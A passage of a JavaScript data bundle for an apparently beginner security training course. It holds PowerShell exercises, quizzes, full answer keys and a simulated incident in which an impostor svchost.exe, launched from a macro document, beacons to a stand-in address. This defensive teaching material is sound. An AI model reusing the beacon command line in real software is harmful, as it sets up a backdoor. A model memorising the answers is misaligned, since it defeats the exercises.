numbers.",type:"simulated_state",condition:"typed(/1\\.\\.5\\s*\\|\\s*(foreach-object|foreach|%)\\s*\\{.*\\$(_|psitem)\\s*\\*\\s*12|1\\.\\.5\\s*\\|\\s*(foreach-object|foreach|%)\\s*\\{.*12\\s*\\*\\s*\\$(_|psitem)/i)",see:{t:"Do something with each",id:"s-do-something-with-each"},near:[{k:"cmd",re:"^1\\.\\.5 ?\\* ?12",fl:"i",html:"That repeats the list twelve times. Use a pipe and a block: <code>1..5 | ForEach-Object { $_ * 12 }</code>."}],hints:["<code>1..5</code> makes five numbers. Send them through a pipe.","The block is <code>{ $_ * 12 }</code>.","Type <code>1..5 | ForEach-Object { $_ * 12 }</code>."],learnHtml:"<code>ForEach-Object</code> runs a block of commands for each object. Inside the curly brackets, <code>$_</code> is the current one.",answer:{cmds:["1..5 | ForEach-Object { $_ * 12 }"]},titleHtml:"Print the numbers 1 to 5, each multiplied by 12",detailHtml:"<code>1..5</code> makes the numbers."},{id:"diff",title:"Compare the ships of Monday and Tuesday. Which one is new?",type:"answer_submitted",prompt:"Ship",accept:["mv nightjar","nightjar"],see:{t:"Compare",id:"s-compare"},near:[{k:"ans",v:"mv halcyon",html:"That one has gone, the arrow points to the left. Which one points to the right?"},{k:"cmd",re:"^compare-object ships-monday\\.txt ships-tuesday\\.txt",fl:"i",html:"That compares the two names, not the contents. Use <code>(Get-Content ...)</code> for each."}],hints:["It needs two things, each in brackets: <code>(Get-Content ships-monday.txt)</code> and the other.","<code>Compare-Object (Get-Content ships-monday.txt) (Get-Content ships-tuesday.txt)</code>. Look for <code>=&gt;</code>.","New on Tuesday is <strong>MV Nightjar</strong>."],learnHtml:"<code>Compare-Object</code> puts two lists side by side and shows only the differences. The arrow points to the side where the line was found.",answer:{v:"mv nightjar"},titleHtml:"Compare the ships of Monday and Tuesday. Which one is new?"},{id:"calc",title:"Show the three largest processes with their memory in megabytes",detail:"A calculated column has the form `@{n='MB'; e={...}}`.",type:"simulated_state",condition:"typed(/(get-process|gps|ps)\\b(?=.*-first 3)(?=.*sort)(?=.*@\\{\\s*(n|name|l|label)\\s*=.*(e|expression)\\s*=\\s*\\{.*1mb)/i)",see:{t:"Your own columns",id:"s-your-own-columns"},near:[{k:"cmd",re:"@\\{(?!.*;).*\\}",fl:"i",html:"Between the name and the expression there is a semicolon: <code>@{n=&#39;MB&#39;; e={...}}</code>."},{k:"if",cond:"tried(/1mb/i) && !tried(/-first 3/i)",html:"The column works. Now only the three largest: <code>Select-Object -First 3 Name, @{...}</code>."}],hints:["Start with what you know: sort by <code>WS</code>, take the first 3, and choose <code>Name</code>.","The new column: <code>@{n=&#39;MB&#39;; e={ $_.WS / 1MB }}</code>. It stands behind a comma.","<code>Get-Process | Sort-Object WS -Descending | Select-Object -First 3 Name, @{n=&#39;MB&#39;; e={ $_.WS / 1MB }}</code>"],learnHtml:"Bytes are hard to read. With a <strong>calculated property</strong> you make your own column: <code>n</code> is its name, <code>e</code> is the calculation. The curly brackets are correct, really.",answer:{cmds:["Get-Process | Sort-Object WS -Descending | Select-Object -First 3 Name, @{n='MB'; e={ $_.WS / 1MB }}"]},titleHtml:"Show the three largest processes with their memory in megabytes",detailHtml:"A calculated column has the form <code>@{n=&#39;MB&#39;; e={...}}</code>."}],flags:[],quiz:[{id:"q1",prompt:"What does `$_` stand for in `Where-Object { $_.Status -eq 'Running' }`?",options:["The last error","The object that is being looked at right now","The first column","A file"],correct:1,explanation:"The objects come through the pipe one after another. `$_` is always the current one.",promptHtml:"What does <code>$_</code> stand for in <code>Where-Object { $_.Status -eq &#39;Running&#39; }</code>?",optionsHtml:["The last error","The object that is being looked at right now","The first column","A file"],explHtml:"The objects come through the pipe one after another. <code>$_</code> is always the current one."},{id:"q2",prompt:"You want to write processes into a CSV file. Which line is right?",options:["`Get-Process > Export-Csv`","`Get-Process | Format-Table | Export-Csv p.csv`","`Export-Csv Get-Process`","`Get-Process | Export-Csv p.csv -NoTypeInformation`"],correct:3,explanation:"Format commands turn objects into instructions for the screen. Use them only at the very end, never before an export.",promptHtml:"You want to write processes into a CSV file. Which line is right?",optionsHtml:["<code>Get-Process &gt; Export-Csv</code>","<code>Get-Process | Format-Table | Export-Csv p.csv</code>","<code>Export-Csv Get-Process</code>","<code>Get-Process | Export-Csv p.csv -NoTypeInformation</code>"],explHtml:"Format commands turn objects into instructions for the screen. Use them only at the very end, never before an export."},{id:"q3",prompt:'Which operator means "greater than"?',options:["`-greater`","`=>`","`>`","`-gt`"],correct:3,explanation:"`>` writes into a file. This is a classic mistake: `5 > 3` makes a file called 3.",promptHtml:"Which operator means &quot;greater than&quot;?",optionsHtml:["<code>-greater</code>","<code>=&gt;</code>","<code>&gt;</code>","<code>-gt</code>"],explHtml:"<code>&gt;</code> writes into a file. This is a classic mistake: <code>5 &gt; 3</code> makes a file called 3."},{id:"q4",prompt:"How do you find out which properties an object has?",options:["`Get-Help Properties`","You have to guess","Pipe it to `Out-Null`","Pipe it to `Get-Member`"],correct:3,explanation:"`Get-Member` lists the names and the methods. `Format-List *` shows them with their values.",promptHtml:"How do you find out which properties an object has?",optionsHtml:["<code>Get-Help Properties</code>","You have to guess","Pipe it to <code>Out-Null</code>","Pipe it to <code>Get-Member</code>"],explHtml:"<code>Get-Member</code> lists the names and the methods. <code>Format-List *</code> shows them with their values."},{id:"q5",prompt:"In `Compare-Object old new`, what does `=>` mean?",options:["The line is only in the first","The line is greater","The line is in both","The line is only in the second"],correct:3,explanation:"The arrow points to the side where it was found. `=>` is new, `<=` has disappeared.",promptHtml:"In <code>Compare-Object old new</code>, what does <code>=&gt;</code> mean?",optionsHtml:["The line is only in the first","The line is greater","The line is in both","The line is only in the second"],explHtml:"The arrow points to the side where it was found. <code>=&gt;</code> is new, <code>&lt;=</code> has disappeared."}],groups:[{title:"Look inside",checks:["gm","fl","sel"]},{title:"Ask questions",checks:["where","sort","group"]},{title:"Tables and files",checks:["csv","json","exp"]},{title:"Do more",checks:["each","diff","calc"]}],walk:`<ol>
<li><code>Get-Service | Get-Member</code></li>
<li><code>Get-Service Spooler | Format-List *</code>: RpcSs</li>
<li><code>Get-Process | Select-Object Name, Id</code></li>
<li><code>(Get-Service | Where-Object Status -eq Stopped).Count</code>: 7</li>
<li><code>Get-Process | Sort-Object WS -Descending | Select-Object -First 1</code>: browser</li>
<li><code>Get-Process | Group-Object Company | Sort-Object Count -Descending</code>: Tide Software has 4</li>
<li><code>Import-Csv crane-jobs.csv | Where-Object Crane -eq 1 | Measure-Object Tons -Sum</code>: 1365</li>
<li><code>(Get-Content gate.json -Raw | ConvertFrom-Json).camera</code>: 8554</li>
<li><code>Get-Service | Export-Csv services.csv -NoTypeInformation</code></li>
<li><code>1..5 | ForEach-Object { $_ * 12 }</code></li>
<li><code>Compare-Object (Get-Content ships-monday.txt) (Get-Content ships-tuesday.txt)</code>: MV Nightjar</li>
<li><code>Get-Process | Sort-Object WS -Descending | Select-Object -First 3 Name, @{n=&#39;MB&#39;; e={$_.WS / 1MB}}</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What is inside an object</li>
<li>How to filter, sort, count and group</li>
<li>How to read and write CSV and JSON</li>
<li>How to compare two states of a computer</li>
</ul>
<h2 id="s-text-or-objects">Text or objects</h2>
<p>In Linux, <code>ps | grep</code> works with lines of text. If a column moves, the command breaks. In PowerShell, each result is an <strong>object</strong> with named <strong>properties</strong>. You ask for a property by its name, wherever it stands on the screen.</p>
<p>What you see is only a small part of an object. The screen shows the most useful properties.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Shows</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get-Service Spooler</code></td>
<td>Three properties</td>
</tr>
<tr>
<td><code>Get-Service Spooler | Format-List *</code></td>
<td>All of them, with values</td>
</tr>
<tr>
<td><code>Get-Service | Get-Member</code></td>
<td>The names of all properties and <strong>methods</strong> (things it can do)</td>
</tr>
</tbody></table></div>
<h2 id="s-the-pipeline">The pipeline</h2>
<p>The sign <code>|</code> hands objects to the next command. Read it as &quot;and then&quot;:</p>
<pre><code>Get-Process | Sort-Object CPU -Descending | Select-Object -First 5
</code></pre>
<p>Get the processes, <em>and then</em> sort them by CPU, the largest first, <em>and then</em> take the first five.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Short</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Where-Object</code></td>
<td><code>where</code>, <code>?</code></td>
<td>Keeps what matches</td>
</tr>
<tr>
<td><code>Sort-Object</code></td>
<td><code>sort</code></td>
<td>Sorts, <code>-Descending</code> turns it round</td>
</tr>
<tr>
<td><code>Select-Object</code></td>
<td><code>select</code></td>
<td>Chooses properties, or <code>-First 5</code>, <code>-Last 5</code></td>
</tr>
<tr>
<td><code>Measure-Object</code></td>
<td><code>measure</code></td>
<td>Counts, <code>-Sum</code>, <code>-Average</code>, <code>-Maximum</code></td>
</tr>
<tr>
<td><code>Group-Object</code></td>
<td><code>group</code></td>
<td>Makes groups and counts them</td>
</tr>
<tr>
<td><code>ForEach-Object</code></td>
<td><code>foreach</code>, <code>%</code></td>
<td>Does something with each one</td>
</tr>
<tr>
<td><code>Compare-Object</code></td>
<td><code>compare</code></td>
<td>Shows differences</td>
</tr>
</tbody></table></div>
<h2 id="s-filter">Filter</h2>
<p>There are two forms. The short one is enough for a single condition.</p>
<pre><code>Get-Service | Where-Object Status -eq Running
Get-Process | Where-Object { $_.WS -gt 100MB -and $_.Name -like &quot;b*&quot; }
</code></pre>
<p>In the long form, <code>$_</code> is the object that is being looked at. PowerShell knows <code>KB</code>, <code>MB</code> and <code>GB</code>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Operator</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>-eq</code>, <code>-ne</code></td>
<td>Equal, not equal</td>
</tr>
<tr>
<td><code>-gt</code>, <code>-ge</code>, <code>-lt</code>, <code>-le</code></td>
<td>Greater, greater or equal, less, less or equal</td>
</tr>
<tr>
<td><code>-like</code></td>
<td>With a star: <code>&quot;files01&quot; -like &quot;files*&quot;</code></td>
</tr>
<tr>
<td><code>-match</code></td>
<td>With a regular expression</td>
</tr>
<tr>
<td><code>-contains</code>, <code>-in</code></td>
<td>Is it in the list?</td>
</tr>
<tr>
<td><code>-and</code>, <code>-or</code>, <code>-not</code></td>
<td>Join conditions</td>
</tr>
</tbody></table></div>
<p>The signs <code>&gt;</code> and <code>&lt;</code> do <strong>not</strong> compare. <code>&gt;</code> writes into a file.</p>
<p><strong>Filter as early as you can.</strong> <code>Get-Process browser</code> is faster than getting everything and filtering afterwards.</p>
<h2 id="s-count-and-group">Count and group</h2>
<pre><code>(Get-Service).Count
Get-Process | Group-Object Company | Sort-Object Count -Descending
Get-ChildItem | Measure-Object Length -Sum
</code></pre>
<p>Group-Object is the best friend of everybody who reads logs. A thousand lines become five groups, and the odd one stands out.</p>
<h2 id="s-csv-and-json">CSV and JSON</h2>
<p><strong>CSV</strong> is a table as text. The first line has the names of the columns. <code>Import-Csv</code> makes one object of each line, with the columns as properties.</p>
<pre><code>Import-Csv jobs.csv | Where-Object Crane -eq 1 | Measure-Object Tons -Sum
Get-Service | Export-Csv services.csv -NoTypeInformation
</code></pre>
<p><strong>JSON</strong> is used by web services and settings. It can hold lists and objects in objects.</p>
<pre><code>$g = Get-Content gate.json -Raw | ConvertFrom-Json
$g.camera.address
$g.guards[0]
</code></pre>
<p><code>-Raw</code> reads the file as one piece. Lists start to count at 0.</p>
<p>Do not put <code>Format-Table</code> or <code>Format-List</code> before an export. They prepare the output for the screen and throw the objects away.</p>
<h2 id="s-do-something-with-each">Do something with each</h2>
<pre><code>1..5 | ForEach-Object { $_ * 12 }
Get-ChildItem *.txt | ForEach-Object { Rename-Item $_ &quot;old-$($_.Name)&quot; -WhatIf }
</code></pre>
<p><code>1..5</code> makes the numbers from 1 to 5.</p>
<h2 id="s-your-own-columns">Your own columns</h2>
<p>A <strong>calculated property</strong> has a name and an expression:</p>
<pre><code>Get-Process | Select-Object Name, @{n=&#39;MB&#39;; e={ [math]::Round($_.WS / 1MB) }}
</code></pre>
<p><code>n</code> is the name of the column, <code>e</code> is how to calculate it.</p>
<h2 id="s-compare">Compare</h2>
<pre><code>Compare-Object (Get-Content monday.txt) (Get-Content tuesday.txt)
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Sign</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>=&gt;</code></td>
<td>Only in the second one: it is new</td>
</tr>
<tr>
<td><code>&lt;=</code></td>
<td>Only in the first one: it has gone</td>
</tr>
</tbody></table></div>
<p>This is how defenders find changes: save a list of services, tasks and programs on a clean computer (a <strong>baseline</strong>), and compare it later.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pipelines" target="_blank" rel="noopener noreferrer">About pipelines</a></li>
<li><a href="https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_comparison_operators" target="_blank" rel="noopener noreferrer">About comparison operators</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"rubegoldberg",title:"A machine for wiping your chin",story:"Rube Goldberg drew machines that did simple things in the most complicated way: a spoon pulls a string, a parrot jumps, a clock swings a napkin. His name is in the dictionary for it. Your pipeline would make him proud.",clue:"Build a pipeline with at least five pipes, for something simple.",when:"typed(/\\|[^|]+\\|[^|]+\\|[^|]+\\|[^|]+\\|/)",link:["Rube Goldberg machines","https://en.wikipedia.org/wiki/Rube_Goldberg_machine"],clueHtml:"Build a pipeline with at least five pipes, for something simple."},{id:"gauss",title:"The boy who was too fast",story:"A teacher wanted some peace and told the class to add all numbers from 1 to 100. Young Carl Friedrich Gauss had the answer in seconds: 50 pairs of 101. The story may be a legend. The mathematics is not.",clue:"Let PowerShell add up all numbers from 1 to 100.",when:"typed(/1\\.\\.100\\s*\\|\\s*measure(-object)?\\s+-s(um)?\\b/i)",link:["Gauss's childhood","https://en.wikipedia.org/wiki/Carl_Friedrich_Gauss#Anecdotes"],clueHtml:"Let PowerShell add up all numbers from 1 to 100."},{id:"excelgenes",title:"The spreadsheet that changed genetics",story:"Excel turns names like SEPT2 and MARCH1 into dates. Scientists found the mistake in about a fifth of the papers they checked in 2016. In 2020 the genes got new names. It was easier than changing Excel.",clue:"Give a CSV file of your own the name of a gene that looks like a date: march1.csv.",when:"tried(/(march1|sept2|dec1)\\.csv/i)",link:["Gene name errors","https://genomebiology.biomedcentral.com/articles/10.1186/s13059-016-1044-7"],clueHtml:"Give a CSV file of your own the name of a gene that looks like a date: march1.csv."}]},{schema_version:1,id:"04-processes",title:"Processes and impostors",summary:"See what is running, who started it and from where. One program on this laptop pretends to be part of Windows.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["windows","processes","powershell","task manager"],objectives:["List and sort processes","Read the path the parent and the command line of a process","Tell a real system process from an impostor","End and start programs safely"],standards:{mitre_attack:["T1036.005","T1057","T1204.002"],nist:["SP 800-61"]},lesson:"lesson.md",desktop:{machine:"win",term:"powershell",apps:["powershell","psadmin","taskmgr","files","guide"],open:["powershell"],files:[{path:"C:\\Users\\Public\\Libraries\\svchost.exe",exe:88,strings:["hxxp://203.0.113.50/t","SHELLSCHOOL lab sample, harmless"],age:0,owner:"mary"},{path:"C:\\Users\\mary\\Downloads\\invoice-7731.docm",content:"PK lab sample",binary:!0,zone:"https://mail.example/att/7731",age:0}],procs:[{pid:5148,ppid:4688,name:"svchost.exe",path:"C:\\Users\\Public\\Libraries\\svchost.exe",cmd:"C:\\Users\\Public\\Libraries\\svchost.exe -u http://203.0.113.50/t -i 60",rss:9400,cpu:1.1,tcpu:12.4,since:"38m"},{pid:4960,ppid:3020,name:"tidetable.exe",path:"C:\\Program Files\\DocWriter\\tidetable.exe",cmd:"tidetable.exe",rss:71e3,cpu:24,tcpu:1410.5,since:"2h",hung:!0,stubborn:!0,pub:"Tide Software",desc:"Tide table"}],net:{conns:[{laddr:"10.20.4.112",lport:50611,raddr:"203.0.113.50",rport:80,state:"Established",pid:5148}]}},checks:[{id:"top",title:"The laptop is slow. Which of your programs has used the most processor time?",type:"answer_submitted",prompt:"Name",accept:["tidetable","tidetable.exe"],see:{t:"List them",id:"s-list-them"},near:[{k:"ans",v:"browser",html:"The browser needs the most memory. Sort by <code>CPU</code>, not by <code>WS</code>."},{k:"ans",v:"system",html:"System needs a lot as well, but it belongs to Windows. Look for a program of Mary."},{k:"cmd",re:"sort(-object)? cpu\\s*$",fl:"i",html:"Good. The largest are now at the bottom. Add <code>-Descending</code>."}],hints:["<code>Get-Process</code> shows all. Sort them by <code>CPU</code>, the largest first.","<code>Get-Process | Sort-Object CPU -Descending | Select-Object -First 5</code>","At the top is <strong>tidetable</strong>, with more than 1400 seconds."],learnHtml:"Every running program is a <strong>process</strong>. The column CPU(s) counts the seconds of work since it started. A program that nobody uses, but with a huge number there, is probably stuck in a loop.",answer:{v:"tidetable"},titleHtml:"The laptop is slow. Which of your programs has used the most processor time?"},{id:"hung",title:"That program has frozen. End it by its name",type:"simulated_state",condition:"noproc(tidetable.exe)",see:{t:"End a program",id:"s-end-a-program"},near:[{k:"cmd",re:"^taskkill \\/im tidetable\\.exe\\s*$",fl:"i",html:"It ignores the friendly request. Add <code>/f</code>, for force."},{k:"cmd",re:"tidetable\\.exe",fl:"i",html:"PowerShell uses the name without <code>.exe</code>: <code>Stop-Process -Name tidetable</code>."},{k:"cmd",re:"^kill tidetable",fl:"i",html:"<code>kill</code> expects a number here. Write <code>Stop-Process -Name tidetable</code>."}],hints:["The verb is <code>Stop</code>, the noun is <code>Process</code>.","<code>Stop-Process -Name tidetable</code>. The ending .exe is left out."],learnHtml:"A frozen program does not react to the mouse any more. PowerShell can end it. There is no question about unsaved work, so be sure that it is the right one.",answer:{cmds:["Stop-Process -Name tidetable"]},titleHtml:"That program has frozen. End it by its name"},{id:"tree",title:"Open the Task Manager and show the processes as a tree",type:"simulated_state",condition:"tm.tree-view",see:{t:"The Task Manager",id:"s-the-task-manager"},near:[],hints:["Open the Task Manager with its icon on the desktop or in the taskbar.","Above the list is a box: &quot;Show as a tree&quot;. Tick it, and look at what stands below docwriter.exe."],learnHtml:"The Task Manager shows the same processes with a mouse. As a tree, it shows who started whom: the <strong>parent</strong> and its children. In this picture, strange relatives are easy to see.",answer:{steps:["Above the list is a box: &quot;Show as a tree&quot;.","Tick it, and look at what stands below docwriter.exe."]},titleHtml:"Open the Task Manager and show the processes as a tree"},{id:"host",title:"`svchost.exe` runs many times. One of them holds the DNS Client, `Dnscache`. What is its process number?",detail:"`tasklist /svc` shows the services inside.",type:"answer_submitted",prompt:"PID",accept:["1236"],see:{t:"The normal family",id:"s-the-normal-family"},near:[{k:"ans",v:"1064",html:"That one holds netsvcs, a large group. Look for the line with Dnscache."},{k:"cmd",re:"^get-service dnscache",fl:"i",html:"That shows the service, but not the process. Use <code>tasklist /svc</code>."}],hints:["Type <code>tasklist /svc</code>. The number stands behind the name.","To find one line in a long list: <code>tasklist /svc | Select-String Dnscache</code>.","Dnscache lives in process <strong>1236</strong>."],learnHtml:"<strong>svchost.exe</strong> is a host for the services of Windows. Many services are not programs of their own, so they live inside one of these hosts. <code>tasklist /svc</code> lists who lives where.",answer:{v:"1236"},titleHtml:"<code>svchost.exe</code> runs many times. One of them holds the DNS Client, <code>Dnscache</code>. What is its process number?",detailHtml:"<code>tasklist /svc</code> shows the services inside."},{id:"imp",title:"One `svchost` does not live in `C:\\Windows\\System32`. What is its number?",type:"answer_submitted",prompt:"PID",accept:["5148"],see:{t:"Who are you really?",id:"s-who-are-you-really"},near:[{k:"ans",v:"1572",html:"That one is in System32 and belongs to Windows. Which path does not begin with C:\\Windows?"},{k:"cmd",re:"^get-process svchost\\s*$",fl:"i",html:"Here they all look the same. Ask for the path: <code>| Select-Object Id, Path</code>."}],hints:["<code>Get-Process svchost</code> has a property called <code>Path</code>.","<code>Get-Process svchost | Select-Object Id, Path</code>. One line looks different.","Number <strong>5148</strong> runs from a folder of the public user."],learnHtml:"Anybody can call a program svchost.exe. But the real ones always run from <code>C:\\Windows\\System32</code>. So look at the paths, not at the names. In your window, most paths are empty, because those processes belong to the system.",answer:{v:"5148"},titleHtml:"One <code>svchost</code> does not live in <code>C:\\Windows\\System32</code>. What is its number?"},{id:"path",title:"In which folder is that file?",type:"answer_submitted",prompt:"Folder",accept:["C:\\Users\\Public\\Libraries","C:\\Users\\Public\\Libraries\\","C:\\Users\\Public\\Libraries\\svchost.exe"],see:{t:"Who are you really?",id:"s-who-are-you-really"},near:[{k:"ans",v:"c:\\users\\public",html:"Nearly. There is one more folder: look at the full path."}],hints:["You have already seen it in the last list, or ask only for this one: <code>Get-Process -Id 5148</code>.","<code>(Get-Process -Id 5148).Path</code> shows the full path. The folder is everything before the file name.","The folder is <strong>C:\\Users\\Public\\Libraries</strong>."],learnHtml:"The folder is the first piece of evidence. <code>C:\\Users\\Public</code> can be written by everybody, so attackers like it. No part of Windows has ever lived there.",answer:{v:"C:\\Users\\Public\\Libraries"},titleHtml:"In which folder is that file?"},{id:"par",title:"Which program started it?",detail:"Every process knows the number of its parent.",type:"answer_submitted",prompt:"Program",accept:["docwriter","docwriter.exe"],see:{t:"Who are you really?",id:"s-who-are-you-really"},near:[{k:"ans",v:"4688",html:"That is the number. What is the name? <code>Get-Process -Id 4688</code>"},{k:"ans",v:"explorer",html:"That is the parent of the parent. Look at ParentProcessId of 5148."}],hints:["<code>Get-CimInstance Win32_Process -Filter &quot;ProcessId=5148&quot;</code> finds it. <code>| Format-List *</code> shows everything.","ParentProcessId is 4688. Now ask who that is: <code>Get-Process -Id 4688</code>.","The parent is <strong>docwriter</strong>, a text program. It probably opened a document with a macro."],learnHtml:"Every process remembers who started it. The real svchost is always started by services.exe. <code>Get-CimInstance Win32_Process</code> knows the number of the parent.",answer:{v:"docwriter"},titleHtml:"Which program started it?",detailHtml:"Every process knows the number of its parent."},{id:"cmdl",title:"Its command line contains an address. Which one?",type:"answer_submitted",prompt:"IP address",accept:["203.0.113.50","http://203.0.113.50/t","203.0.113.50/t"],see:{t:"Who are you really?",id:"s-who-are-you-really"},near:[{k:"ans",v:"10.20.4.112",html:"That is this laptop. Look in the command line of 5148."}],hints:["It stands in the same object: the property is called <code>CommandLine</code>.","<code>(Get-CimInstance Win32_Process -Filter &quot;ProcessId=5148&quot;).CommandLine</code>","It calls <strong>203.0.113.50</strong>, every 60 seconds. That is how a backdoor asks for orders."],learnHtml:"The <strong>command line</strong> is what was typed to start the program, with all options. Attackers often leave addresses there. For defenders it is the best source of all.",answer:{v:"203.0.113.50"},titleHtml:"Its command line contains an address. Which one?"},{id:"sig",title:"Check the signature of the file",type:"simulated_state",condition:"signature == /C/Users/Public/Libraries/svchost.exe",see:{t:"Who are you really?",id:"s-who-are-you-really"},near:[{k:"cmd",re:"signature.*system32",fl:"i",html:"That is the real one, and it is valid. Check the file in <code>C:\\Users\\Public\\Libraries</code>."}],hints:["You did this in the lab about files: <code>Get-AuthenticodeSignature</code>, and the path.","<code>Get-AuthenticodeSignature C:\\Users\\Public\\Libraries\\svchost.exe</code>"],learnHtml:"Everything that belongs to Windows is signed by Microsoft. A file without a signature, with the name of a Windows program, is the last proof you need.",answer:{cmds:["Get-AuthenticodeSignature C:\\Users\\Public\\Libraries\\svchost.exe"]},titleHtml:"Check the signature of the file"},{id:"who",title:"As which account does the service program `shipsync` run?",detail:"Your normal window may not see it. Use **PowerShell (Admin)**.",type:"answer_submitted",prompt:"Account",accept:["system","nt authority\\system","localsystem","local system"],see:{t:"List them",id:"s-list-them"},near:[{k:"ans",v:"mary",html:"You started it neither by hand nor as Mary. Look at the column UserName in the administrator window."},{k:"cmd",re:"includeusername",fl:"i",html:"This needs administrator rights. Use the window PowerShell (Admin)."}],hints:["Open <strong>PowerShell (Admin)</strong> from the desktop, and answer Yes.","There, <code>Get-Process</code> knows the parameter <code>-IncludeUserName</code>.","<code>Get-Process shipsync -IncludeUserName</code> shows NT AUTHORITY*<em>SYSTEM</em>*. This account may do everything on this computer."],learnHtml:"<strong>User Account Control</strong> gives you two windows: the normal one with small rights, and one for administrators. Only the second one may see who owns the processes of others.",answer:{v:"system"},titleHtml:"As which account does the service program <code>shipsync</code> run?",detailHtml:"Your normal window may not see it. Use <strong>PowerShell (Admin)</strong>."},{id:"kill",title:"End the impostor by its number, not by its name",type:"simulated_state",condition:"noproc(5148) && !noproc(1064)",see:{t:"End a program",id:"s-end-a-program"},near:[{k:"cmd",re:"stop-process.*-name svchost|^taskkill.*svchost",fl:"i",html:"Dangerous! That name belongs to Windows as well. Use the number: <code>Stop-Process -Id 5148</code>."}],hints:["<code>Stop-Process</code> also takes <code>-Id</code>.","Type <code>Stop-Process -Id 5148</code>."],learnHtml:"Now end the impostor. If you use the name, you also hit the real hosts, and Windows may stop. The number is unique.",answer:{cmds:["Stop-Process -Id 5148"]},titleHtml:"End the impostor by its number, not by its name"},{id:"what",title:"You want to end every `browser` process. Ask first what would happen",type:"simulated_state",condition:"typed(/(stop-process|spps|kill)\\b(?=.*browser)(?=.*-wh?a?t?i?f?)|browser.*\\|\\s*(stop-process|spps|kill)\\s+-wh?/i)",see:{t:"End a program",id:"s-end-a-program"},near:[{k:"if",cond:"noproc(browser.exe)",html:"Now all tabs are closed. You wanted to look first: <code>Stop-Process -Name mailbox -WhatIf</code> would have told you. Press Reset at the top, or start it again and ask with -WhatIf."}],hints:["<code>Stop-Process</code> with the name, and <code>-WhatIf</code> at the end.","Type <code>Stop-Process -Name browser -WhatIf</code>."],learnHtml:"A browser has many processes. Before you end several at once, let PowerShell list them. <code>-WhatIf</code> changes nothing.",answer:{cmds:["Stop-Process -Name browser -WhatIf"]},titleHtml:"You want to end every <code>browser</code> process. Ask first what would happen"}],flags:[],quiz:[{id:"q1",prompt:"Why is `svchost.exe` in the list so often?",options:["It is a mistake","One for each user","It holds the services of Windows, in several groups","It is a virus that copies itself"],correct:2,explanation:"Many services are libraries and need a host. Splitting them into groups keeps a crash in one from ending all of them.",promptHtml:"Why is <code>svchost.exe</code> in the list so often?",optionsHtml:["It is a mistake","One for each user","It holds the services of Windows, in several groups","It is a virus that copies itself"],explHtml:"Many services are libraries and need a host. Splitting them into groups keeps a crash in one from ending all of them."},{id:"q2",prompt:"What is the best sign that a `svchost.exe` is an impostor?",options:["It has a high number","It is in the list twice","It uses memory","It does not run from `C:\\Windows\\System32`, and `services.exe` did not start it"],correct:3,explanation:"Names are free to choose. Path, parent, account and signature are harder to fake together.",promptHtml:"What is the best sign that a <code>svchost.exe</code> is an impostor?",optionsHtml:["It has a high number","It is in the list twice","It uses memory","It does not run from <code>C:\\Windows\\System32</code>, and <code>services.exe</code> did not start it"],explHtml:"Names are free to choose. Path, parent, account and signature are harder to fake together."},{id:"q3",prompt:"A text program starts an unknown program. What does that suggest?",options:["A normal update","A document with a macro that ran code","The printer","Nothing at all"],correct:1,explanation:"Office programs hardly ever start other programs. Security tools watch exactly this pair of parent and child.",promptHtml:"A text program starts an unknown program. What does that suggest?",optionsHtml:["A normal update","A document with a macro that ran code","The printer","Nothing at all"],explHtml:"Office programs hardly ever start other programs. Security tools watch exactly this pair of parent and child."},{id:"q4",prompt:"Why did we end the impostor by its number?",options:["Numbers are faster","Because the name `svchost` would also hit parts of Windows","Names do not work","To save memory"],correct:1,explanation:"`Stop-Process -Name svchost -Force` could take down half of Windows. The number is unique.",promptHtml:"Why did we end the impostor by its number?",optionsHtml:["Numbers are faster","Because the name <code>svchost</code> would also hit parts of Windows","Names do not work","To save memory"],explHtml:"<code>Stop-Process -Name svchost -Force</code> could take down half of Windows. The number is unique."},{id:"q5",prompt:"In a real incident, what would you do before you end a malicious process?",options:["Note path, hash, command line, parent and connections, and take the computer off the network","Delete the browser history","Nothing","Restart the computer"],correct:0,explanation:"When the process is gone, so is the evidence in memory. Collect first, then act.",promptHtml:"In a real incident, what would you do before you end a malicious process?",optionsHtml:["Note path, hash, command line, parent and connections, and take the computer off the network","Delete the browser history","Nothing","Restart the computer"],explHtml:"When the process is gone, so is the evidence in memory. Collect first, then act."}],groups:[{title:"Why is it so slow?",checks:["top","hung"]},{title:"The family tree",checks:["tree","host"]},{title:"The impostor",checks:["imp","path","par","cmdl","sig"]},{title:"Act",checks:["who","kill","what"]}],walk:`<ol>
<li><code>Get-Process | Sort-Object CPU -Descending | Select-Object -First 3</code>: tidetable</li>
<li><code>Stop-Process -Name tidetable</code></li>
<li>Task Manager, tick &quot;Show as a tree&quot;</li>
<li><code>tasklist /svc</code>: Dnscache is in 1236</li>
<li><code>Get-Process svchost | Select-Object Id, Path</code>: 5148 has another path</li>
<li>The folder is <code>C:\\Users\\Public\\Libraries</code></li>
<li><code>Get-CimInstance Win32_Process -Filter &quot;ProcessId=5148&quot; | Format-List *</code>: the parent is 4688, docwriter</li>
<li>In the same output: 203.0.113.50</li>
<li><code>Get-AuthenticodeSignature C:\\Users\\Public\\Libraries\\svchost.exe</code>: NotSigned</li>
<li>PowerShell (Admin): <code>Get-Process shipsync -IncludeUserName</code>: SYSTEM</li>
<li><code>Stop-Process -Id 5148</code></li>
<li><code>Stop-Process -Name browser -WhatIf</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to see what runs, and what it costs</li>
<li>Which processes belong to Windows</li>
<li>How to unmask a program that only pretends to</li>
<li>How to end and start programs</li>
</ul>
<h2 id="s-list-them">List them</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
